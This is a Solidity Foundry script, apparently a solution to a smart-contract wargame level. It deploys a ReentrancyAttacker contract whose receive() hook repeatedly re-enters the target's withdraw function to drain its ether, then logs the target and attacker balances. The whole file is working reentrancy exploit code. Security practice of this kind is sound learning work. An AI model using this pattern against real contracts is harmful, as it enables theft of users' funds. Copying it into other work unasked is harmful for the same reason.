// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {BaseLevelScript} from "./BaseLevel.s.sol";
import "forge-std/Script.sol";
import "forge-std/console2.sol";

// TODO: Define the target contract interface
interface ITarget {
    // Add interface methods here
    function withdraw(uint256 _amount) external;
    function donate(address _to) external payable;
    function balanceOf(address _who) external view returns (uint256 balance);
}

contract ReentrancyAttacker {

    address public target;
    uint256 public withdrawAmount;

    constructor(address _target) payable {
        target = _target;
    }

    function donateToTarget() external payable {
        ITarget(target).donate{value: msg.value}(address(this));
    }

    function attack(uint256 _amount) external {
        withdrawAmount = _amount;
        ITarget(target).withdraw(_amount);
    }
    
    receive() external payable {
        // Re-enter the target contract if it still has balance
        if (address(target).balance >= withdrawAmount) {
            ITarget(target).withdraw(withdrawAmount);
        }
    }
}

contract LevelScript is BaseLevelScript {
    function run() external {
        setUpBase();

        ITarget target = ITarget(INSTANCE);

        // Check the target contract balance before the attack
        console2.log("Target contract balance before attack:", INSTANCE.balance);
     
     // create attacker contract with funds
        ReentrancyAttacker reentrance = new ReentrancyAttacker{value: 0.01 ether}(address(target));
        
        
        // Donate some ETH to the target contract from the attacker contract
        reentrance.donateToTarget{value: 0.001 ether}();

        reentrance.attack(0.001 ether);

        // Check the target contract balance after the attack
        console2.log("Target contract balance after attack:", INSTANCE.balance);
        console2.log("Attacker contract balance after attack:", address(reentrance).balance);

        tearDownBase();
    }
}



